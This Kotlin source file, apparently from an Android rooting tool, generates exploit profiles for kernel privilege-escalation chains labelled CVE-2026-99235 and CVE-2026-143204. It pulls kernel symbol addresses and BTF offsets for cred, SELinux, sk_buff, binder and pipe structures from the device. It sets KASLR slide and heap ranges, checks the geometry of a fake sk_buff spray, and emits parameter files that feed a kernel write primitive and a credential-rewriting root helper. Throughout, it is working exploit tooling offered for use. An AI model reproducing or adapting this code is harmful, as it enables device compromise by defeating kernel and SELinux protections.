package com.extractkit.app

import android.content.Context

/**
 * 9.538：统一锻造器 —— 标定一次，参数适配所有链路。
 *
 * 标定成功后 [EkSymsStore] 已把本机 kallsyms 全表落盘。本对象从那份表按需现场
 * 生成各链路 profile，表外内核不再一刀切拒跑：
 *   - 99235：7 个链接来自本机 kallsyms；57 个必需结构值来自标定导入镜像的 BTF（47 个布局成员 + 9 个 cred 身份槽 + tpf_stride），
 *            加上 payload 内固定的 cred 槽 0x400，共 58 个必需结构键一起落盘（fef_len 可选，旧内核无 len 成员时省略）。
 *            不再按 KMI 或 g142 默认布局跨内核硬套；引擎的每个字段访问都读这张表。
 *   - 53361：代理 [Ek53361Gen]（结构偏移按 KMI + 5 个符号锚点）。
 *
 * 所有输出 release 写成本机全串，与 profile.rs 的 validate_release 严格校验一致。
 */
internal object EkProfileForge {

    /** 99235 的 7 键顺序，必须与 profile.rs 一致。 */
    private val KEYS_99235 = listOf(
        "trace_event_reg", "global_trace", "named_triggers", "trigger_hist_cmd",
        "init_task", "ok_to_free_tracepoints", "selinux_state",
    )

    private val HEX_RE = Regex("^0x[0-9a-f]+$")

    /** 99235 引擎的非 cred 身份 BTF 字段（47 个）：profile 键、BTF 类型、成员名。 */
    private val FIELDS_99235 = listOf(
        Triple("task_cred", "task_struct", "cred"),
        Triple("task_real_cred", "task_struct", "real_cred"),
        Triple("task_tasks", "task_struct", "tasks"),
        Triple("task_pid", "task_struct", "pid"),
        Triple("cred_security", "cred", "security"),
        Triple("cred_user", "cred", "user"),
        Triple("cred_user_ns", "cred", "user_ns"),
        Triple("cred_ucounts", "cred", "ucounts"),
        Triple("cred_group", "cred", "group_info"),
        Triple("cred_cap_inh", "cred", "cap_inheritable"),
        Triple("cred_cap_perm", "cred", "cap_permitted"),
        Triple("cred_cap_eff", "cred", "cap_effective"),
        Triple("cred_cap_bset", "cred", "cap_bset"),
        Triple("cred_cap_amb", "cred", "cap_ambient"),
        Triple("tef_call", "trace_event_file", "event_call"),
        Triple("tef_tr", "trace_event_file", "tr"),
        Triple("tef_triggers", "trace_event_file", "triggers"),
        Triple("evd_list", "event_trigger_data", "list"),
        Triple("evd_priv", "event_trigger_data", "private_data"),
        Triple("evd_cmdops", "event_trigger_data", "cmd_ops"),
        Triple("evd_named", "event_trigger_data", "named_list"),
        Triple("evd_name", "event_trigger_data", "name"),
        Triple("htd_file", "hist_trigger_data", "event_file"),
        Triple("tec_class", "trace_event_call", "class"),
        Triple("tclass_system", "trace_event_class", "system"),
        Triple("tef_flags", "trace_event_file", "flags"),
        Triple("tef_sm_ref", "trace_event_file", "sm_ref"),
        Triple("tef_tm_ref", "trace_event_file", "tm_ref"),
        Triple("tec_tp", "trace_event_call", "tp"),
        Triple("tec_flags", "trace_event_call", "flags"),
        Triple("tclass_probe", "trace_event_class", "probe"),
        Triple("tclass_reg", "trace_event_class", "reg"),
        Triple("tclass_fields", "trace_event_class", "fields"),
        Triple("fef_link", "ftrace_event_field", "link"),
        Triple("fef_name", "ftrace_event_field", "name"),
        Triple("fef_type", "ftrace_event_field", "type"),
        Triple("fef_filter_type", "ftrace_event_field", "filter_type"),
        Triple("fef_offset", "ftrace_event_field", "offset"),
        Triple("fef_size", "ftrace_event_field", "size"),
        Triple("fef_is_signed", "ftrace_event_field", "is_signed"),
        Triple("tp_name", "tracepoint", "name"),
        Triple("tp_static_call_key", "tracepoint", "static_call_key"),
        Triple("tp_iterator", "tracepoint", "iterator"),
        Triple("tp_funcs", "tracepoint", "funcs"),
        Triple("tpf_func", "tracepoint_func", "func"),
        Triple("tpf_data", "tracepoint_func", "data"),
        Triple("tpf_prio", "tracepoint_func", "prio"),
    )

    /** cred 身份槽位（9 个）：98260 注入时按这组字段改写清零窗口；随 99235 profile 一并落盘，不改 99235 的 7 个链接键。 */
    internal val CRED_ID_FIELDS = listOf(
        "usage", "uid", "gid", "suid", "sgid", "euid", "egid", "fsuid", "fsgid",
    )

    /** 47 个布局成员 + 9 个 cred 身份槽 + 按 sizeof 计算的 tpf_stride + cred_off（payload 固定槽）= 58 键。fef_len 另按存在性可选。 */
    internal val KEYS_99235_STRUCT: List<String> =
        FIELDS_99235.map { it.first } + CRED_ID_FIELDS.map { "cred_$it" } + "tpf_stride" + "cred_off"

    private fun asset(ctx: Context, name: String): ByteArray? =
        runCatching { ctx.assets.open(name).use { it.readBytes() } }.getOrNull()

    private fun hex(v: Long): String = "0x" + java.lang.Long.toHexString(v)

    /** 兼容 NAME 0xADDR / ADDR TYPE NAME / ADDR NAME 三种表格式。 */
    private fun parseSyms(text: String): Map<String, Long> {
        val out = HashMap<String, Long>(4096)
        for (raw in text.lineSequence()) {
            val line = raw.trim()
            if (line.isEmpty() || line.startsWith("#")) continue
            val t = line.split(' ', '\t').filter { it.isNotEmpty() }
            when {
                t.size >= 3 && t[0].startsWith("0x") -> put(out, t[2], t[0])
                t.size >= 3 && !t[0].startsWith("0x") && t[1].startsWith("0x") -> put(out, t[0], t[1])
                t.size == 2 && t[1].startsWith("0x") -> put(out, t[0], t[1])
                t.size >= 3 && !t[0].startsWith("0x") && !t[1].startsWith("0x") -> put(out, t[2], t[0])
            }
        }
        return out
    }

    private fun put(m: MutableMap<String, Long>, name: String, hexAddr: String) {
        if (m.containsKey(name)) return
        // 用 BigInteger.longValue() 取低 64 位补码，Long.toHexString() 能原样还原。
        val h = hexAddr.removePrefix("0x").removePrefix("0X")
        val v: Long = try {
            java.math.BigInteger(h, 16).toLong()
        } catch (_: Throwable) {
            return
        }
        if (v == 0L) return
        m[name] = v
    }

    private fun symsOf(syms: ByteArray): Map<String, Long>? =
        runCatching { parseSyms(String(syms, Charsets.UTF_8)) }.getOrNull()

    // ---------- 99235：7 链接 + 58 结构键（+ 可选 fef_len），全部来自本机标定 ----------

    /** 从本机标定 BTF 提取布局；任一字段缺失返回 null，不悄悄回退旧内核默认值。 */
    fun structure99235(btf: Btf): Map<String, String>? {
        val out = LinkedHashMap<String, String>(KEYS_99235_STRUCT.size)
        for ((key, struct, member) in FIELDS_99235) {
            val off = btf.memberOffset(struct, member) ?: return null
            if (off < 0) return null
            out[key] = hex(off.toLong())
        }
        // 98260 的 root helper 按这组字段改写清零窗口；标定一次即随 BTF 落盘。
        for (member in CRED_ID_FIELDS) {
            val off = btf.memberOffset("cred", member) ?: return null
            if (off < 0) return null
            out["cred_$member"] = hex(off.toLong())
        }
        val tpFuncSize = btf.sizeOf("tracepoint_func") ?: return null
        if (tpFuncSize <= 0) return null
        out["tpf_stride"] = hex(tpFuncSize.toLong())
        // 5.15.194/197 没有 len 成员：省略键即零初始化语义，不能伪造偏移。
        btf.memberOffset("ftrace_event_field", "len")?.let { off ->
            if (off >= 0) out["fef_len"] = hex(off.toLong())
        }
        out["cred_off"] = hex(0x400L)
        return if (KEYS_99235_STRUCT.all { out[it]?.matches(HEX_RE) == true }) out else null
    }

    /** 纯函数版，便于单测拿 full ksg + 布局直接核对。 */
    fun forge99235Text(kernel: String, syms: ByteArray, structures: Map<String, String>? = null): String? {
        val s = symsOf(syms) ?: return null
        val vals = ArrayList<String>(KEYS_99235.size)
        for (k in KEYS_99235) {
            val v = s[k] ?: return null
            vals.add(hex(v))
        }
        val layout = structures ?: return null
        for (k in KEYS_99235_STRUCT) {
            if (layout[k]?.matches(HEX_RE) != true) return null
        }
        val optionalLen = layout["fef_len"]
        if (optionalLen != null && !optionalLen.matches(HEX_RE)) return null
        val tok = Ek99235Table.tokenOf(kernel) ?: "local"
        val sb = StringBuilder(560)
        sb.append("# CVE-2026-99235 link + structure profile\n")
        sb.append("# generated by EkProfileForge from local calibration: kallsyms 7/7 + BTF 57/57 + cred slot\n")
        sb.append("release=").append(kernel).append('\n')
        sb.append("token=").append(tok).append('\n')
        for (i in KEYS_99235.indices) {
            sb.append(KEYS_99235[i]).append('=').append(vals[i]).append('\n')
        }
        for (k in KEYS_99235_STRUCT) {
            sb.append(k).append('=').append(layout[k]).append('\n')
        }
        if (optionalLen != null) sb.append("fef_len=").append(optionalLen).append('\n')
        return sb.toString()
    }

    fun forge99235(ctx: Context, kernel: String, syms: ByteArray): String? =
        forge99235Text(kernel, syms, EkSymsStore.structureFor(ctx, kernel))


    // ---------- 143204：上游 uar 的扁平 JSON profile（42 键） ----------

    /**
     * 9.688（用户 m11905「标定解析器也要更新 适配新的4个链路」）：CVE-2026-143204 的本机 profile 生成器。
     *
     * 上游 uar 只认它自己那套 JSON（`payload/src/ek143204/profile.c` 里 PJ_NUM/PJ_STR 两张表），
     * 所以这里不是「再拼一份 cfg」，而是逐键对着那张表来：数值键从本机 BTF 现场算，
     * 5 个符号键从本机 kallsyms 取，剩下几个只能取常量（写清理由），随后跑一遍 uar 的几何自检。
     * 任何一项拿不到就返回 null —— 宁可不出 profile，也不把别的 build 的偏移塞进写原语。
     */

    /** 上游 profile.c 里 5 个必填符号键（PJ_NUM 非 OPT）。 */
    internal val SYMS_143204 = listOf(
        "anon_pipe_buf_ops", "sock_ofree", "selinux_state",
        "module_notify_list", "tracepoint_sys_exit",
    )

    /** 结构派生键：profile 键 → (结构, 成员)；binder_self_off / fclones_skb2_off / pipe_buffer_size 另行处理。 */
    private val FIELDS_143204 = listOf(
        Triple("cred_uid_off", "cred", "uid"),
        Triple("cred_euid_off", "cred", "euid"),
        Triple("cred_securebits_off", "cred", "securebits"),
        Triple("cred_cap_effective_off", "cred", "cap_effective"),
        Triple("cred_cap_bset_off", "cred", "cap_bset"),
        Triple("selinux_enforcing_off", "selinux_state", "enforcing"),
        Triple("sk_omem_alloc_off", "sock", "sk_omem_alloc"),
        Triple("tcp_ooo_queue_off", "tcp_sock", "out_of_order_queue"),
        Triple("tracepoint_funcs_off", "tracepoint", "funcs"),
        Triple("module_notify_head_off", "blocking_notifier_head", "head"),
        Triple("skb_sk_off", "sk_buff", "sk"),
        Triple("skb_destructor_off", "sk_buff", "destructor"),
        Triple("skb_fclone_byte_off", "sk_buff", "fclone"),
        Triple("skb_truesize_off", "sk_buff", "truesize"),
        Triple("skb_users_off", "sk_buff", "users"),
        Triple("fclones_ref_off", "sk_buff_fclones", "fclone_ref"),
        Triple("binder_pid_off", "binder_proc", "pid"),
        Triple("binder_cred_off", "binder_proc", "cred"),
        Triple("pipe_buffer_ops_off", "pipe_buffer", "ops"),
    )

    /**
     * 常量项，全是「这条链的协议」而不是某颗内核的布局：
     * - page_size 4096：uar 的 RTHDR_OPTLEN=448、kmalloc-512 档位与分页写死在同一套算术里；
     * - slide_align 0x200000：Android 4k arm64 的 KASLR 步长；
     * - slide_min/slide_max、heap_va：39 位 VA（6.6/6.12/6.18 都 open 在 0xffffff80…0xffffffc0…）；
     * - txopt_size 64：setsockopt 写进去的 fake txoptions 字节数，几何自检的前提；
     * - binder_obj_align 1024：fake binder_proc 落 kmalloc-1k；
     * - phle_kobj_delta 0：vivo 的 hooks_defend / knox 偏移才有值（上游 vivo=3424），其余家族为 0。
     */
    private const val P143204_PAGE_SIZE = 4096L
    private const val P143204_SLIDE_ALIGN = 0x200000L
    private const val P143204_SLIDE_MIN = 0xf8fe00000L
    private const val P143204_SLIDE_MAX = 0x2eafa00000L
    private const val P143204_HEAP_MIN = -0x8000000000L      // 0xffffff8000000000（有符号字面量）
    private const val P143204_HEAP_MAX = -0x4000000000L      // 0xffffffc000000000
    private const val P143204_TXOPT = 64L
    private const val P143204_BINDER_ALIGN = 1024L

    /**
     * 这条链能覆盖哪些 KMI：只看几何是否成立，不看版本号写法。
     *
     * 本机 D:/boot 的官方镜像推到 28 条 profile，落在 5.15 / 6.1 / 6.6 / 6.12 四族（9.737 已删除无 boot 的一加 PYB110 6.18 表项）；
     * 5.4.295-qgki 那两张没有 BTF，推不出偏移，不进表。5.15 有独立佐证：HAN-Root（Origins-Eternity/HAN-Root，
     * Apache-2.0）给 5.15.194 写的参数表里 KP_SELINUX_STATE/KP_ANON_PIPE_BUF_OPS 与我们 BTF+符号表推出来的
     * sym_selinux_state/sym_anon_pipe_buf_ops 逐位相同，且它注明 5.15.180 与 5.15.194 结构布局一致 —— 
     * 即 5.15 族的偏移与 6.x 一样可由镜像现场推出，不是死版。
     *
     * 不在这个集合里的（4.x/5.4/5.10）连 BTF 几何都没验过，直接给「不适配」，省得白跑一遍解析。
     */
    fun supports143204(kernel: String): Boolean {
        // Honor g160 只接受自己的 75 键官方档案，不能再生成本机 legacy 档。
        if (EkHonorProfile.isHonor(kernel)) return false
        val kmi = kernel.substringBefore('-').split('.').take(2).joinToString(".")
        return kmi in setOf("5.15", "6.1", "6.6", "6.12", "6.18")
    }

    private fun hexOrDec(v: Long): String = v.toString()

    /** 结构派生项；任一结构/成员在 BTF 里找不到就返回 null（不猜默认值）。 */
    fun structure143204(btf: Btf): Map<String, String>? = structure143204Detail(btf).first

    /** 带原因的版本：标定日志要把「哪一项缺」写出来，不然用户只看到「失败了」。 */
    fun structure143204Detail(btf: Btf): Pair<Map<String, String>?, String?> {
        val out = LinkedHashMap<String, String>(40)
        for ((key, struct, member) in FIELDS_143204) {
            val off = btf.memberOffset(struct, member)
                ?: return null to (struct + " 里找不到 " + member + "（" + key + "）")
            if (off < 0) return null to (struct + "." + member + " 偏移为负")
            out[key] = hexOrDec(off.toLong())
        }
        val skbSize = btf.sizeOf("sk_buff")
            ?: return null to "BTF 里没有 sk_buff 的尺寸（skb2 槽位算不出）"
        out["fclones_skb2_off"] = hexOrDec(skbSize.toLong())
        val pipeSize = btf.sizeOf("pipe_buffer")
            ?: return null to "BTF 里没有 pipe_buffer 的尺寸"
        out["pipe_buffer_size"] = hexOrDec(pipeSize.toLong())
        // binder_self_off 指的是 binder_proc.freeze_wait 里那条 wait list 的 next/prev（self 指针）：
        // wait_queue_head{ spinlock_t lock; struct list_head head; } ⇒ 成员偏移 + 8。
        val fw = btf.memberOffset("binder_proc", "freeze_wait")
            ?: return null to "BTF 里找不到 binder_proc.freeze_wait（binder_self_off）"
        out["binder_self_off"] = hexOrDec(fw.toLong() + 8L)
        out["binder_obj_align"] = hexOrDec(P143204_BINDER_ALIGN)
        out["phle_kobj_delta"] = "0"
        out["txopt_size"] = hexOrDec(P143204_TXOPT)
        out["page_size"] = hexOrDec(P143204_PAGE_SIZE)
        out["slide_align"] = hexOrDec(P143204_SLIDE_ALIGN)
        out["slide_min"] = hexOrDec(P143204_SLIDE_MIN)
        out["slide_max"] = hexOrDec(P143204_SLIDE_MAX)
        out["heap_va_min"] = hexOrDec(P143204_HEAP_MIN)
        out["heap_va_max"] = hexOrDec(P143204_HEAP_MAX)
        geometry143204(out)?.let { return null to it }
        return out to null
    }

    /** uar.c:1580-1601 同一个几何自检：任何一条不成立，profile 加载后也会被拒。 */
    fun geometry143204(v: Map<String, String>): String? {
        fun n(k: String): Long? = v[k]?.toLongOrNull()
        val txopt = n("txopt_size") ?: return "缺 txopt_size"
        val skb2 = n("fclones_skb2_off") ?: return "缺 fclones_skb2_off"
        val fref = n("fclones_ref_off") ?: return "缺 fclones_ref_off"
        val users = n("skb_users_off") ?: return "缺 skb_users_off"
        if (txopt > 448L || txopt + 448L > 512L) return "txopt_size=" + txopt + " 超出 448/512 窗口"
        val fakeOff = skb2 - txopt
        val frefOff = fref - txopt
        if (fakeOff < 0 || fakeOff + users + 4L > 448L) {
            return "fake skb 溢出：skb2=" + skb2 + " txopt=" + txopt + " users=" + users
        }
        if (frefOff < 0 || frefOff + 4L > 448L) return "fclone_ref 溢出：ref=" + fref + " txopt=" + txopt
        return null
    }

    /** 纯函数版：给一份符号表 + 结构表，出上游可读的扁平 JSON。任一必填键缺就返回 null。 */
    fun forge143204Text(
        kernel: String,
        syms: ByteArray,
        structures: Map<String, String>? = null,
        arch: String = "arm64",
    ): String? {
        // expression body 里不能 return，符号表解析失败必须先落到局部变量再判。
        val table = symsOf(syms) ?: return null
        return forge143204(kernel, table, structures, arch)
    }

    /** 标定页手上已经是一张 Map，不必为拼 JSON 再把符号表写回文本。 */
    fun forge143204(
        kernel: String,
        table: Map<String, Long>,
        structures: Map<String, String>?,
        arch: String = "arm64",
    ): String? {
        if (kernel.isBlank() || kernel == "?") return null
        if (!supports143204(kernel)) return null
        val layout = structures ?: return null
        if (geometry143204(layout) != null) return null
        val sb = StringBuilder(1400)
        sb.append("{\n")
        sb.append("  \"format\": 1,\n")
        // verified=0：这份是现场算的，没有在任何一台设备上跑通过。上游那两份 verified=1 是作者人工核的。
        sb.append("  \"verified\": 0,\n")
        sb.append("  \"cve\": \"CVE-2026-143204\",\n")
        sb.append("  \"release\": \"").append(jsonEsc(kernel)).append("\",\n")
        sb.append("  \"arch\": \"").append(jsonEsc(arch)).append("\",\n")
        sb.append("  \"label\": \"本地标定·").append(jsonEsc(kernel.substringBefore('-'))).append("\",\n")
        for (name in SYMS_143204) {
            // Only the tracepoint symbol has a double-underscore alias in kallsyms.
            // Never substitute another required symbol with an unrelated address.
            val v = table[name]
                ?: (if (name == "tracepoint_sys_exit") table["__tracepoint_sys_exit"] else null)
                ?: return null
            if (v == 0L) return null
            // Kernel text symbols are canonical high addresses (negative signed Longs).
            // Emit them as quoted 0x hex, as the bundled profiles and the C parser expect.
            val rendered = if (v < 0) "\"0x" + java.lang.Long.toHexString(v) + "\"" else v.toString()
            sb.append("  \"sym_").append(name).append("\": ").append(rendered).append(",\n")
        }
        val order = listOf(
            "page_size", "slide_align", "slide_min", "slide_max",
            "heap_va_min", "heap_va_max",
            "cred_uid_off", "cred_euid_off", "cred_securebits_off",
            "cred_cap_effective_off", "cred_cap_bset_off",
            "selinux_enforcing_off", "sk_omem_alloc_off", "tcp_ooo_queue_off",
            "tracepoint_funcs_off", "module_notify_head_off", "phle_kobj_delta",
            "txopt_size", "skb_sk_off", "skb_destructor_off", "skb_fclone_byte_off",
            "skb_truesize_off", "skb_users_off", "fclones_skb2_off", "fclones_ref_off",
            "binder_pid_off", "binder_cred_off", "binder_self_off", "binder_obj_align",
            "pipe_buffer_size", "pipe_buffer_ops_off",
        )
        for ((i, key) in order.withIndex()) {
            val v = layout[key]?.toLongOrNull() ?: return null
            // The C parser rejects a negative numeric token, while the high canonical
            // heap_va_min/max are negative signed Longs in the Kotlin layout. Emit them
            // as quoted hex strings: pj_apply_str falls back to strtoull(...,0) for
            // address strings, exactly like the bundled upstream profiles.
            val rendered = if (v < 0) "\"0x" + java.lang.Long.toHexString(v) + "\"" else v.toString()
            sb.append("  \"").append(key).append("\": ").append(rendered)
            sb.append(if (i == order.size - 1) "\n" else ",\n")
        }
        sb.append("}\n")
        return sb.toString()
    }

    private fun jsonEsc(s: String): String {
        val sb = StringBuilder(s.length + 8)
        for (c in s) {
            when (c) {
                '\\' -> sb.append("\\\\")
                '"' -> sb.append("\\\"")
                '\n' -> sb.append("\\n")
                '\r' -> sb.append("\\r")
                '\t' -> sb.append("\\t")
                else -> if (c < ' ') sb.append(String.format("\\u%04x", c.code)) else sb.append(c)
            }
        }
        return sb.toString()
    }
    // ---------- 53361：代理 ----------

    fun forge53361(ctx: Context, kernel: String, kmi: String, syms: ByteArray): String? =
        Ek53361Gen.build(ctx, kernel, kmi, syms)
}
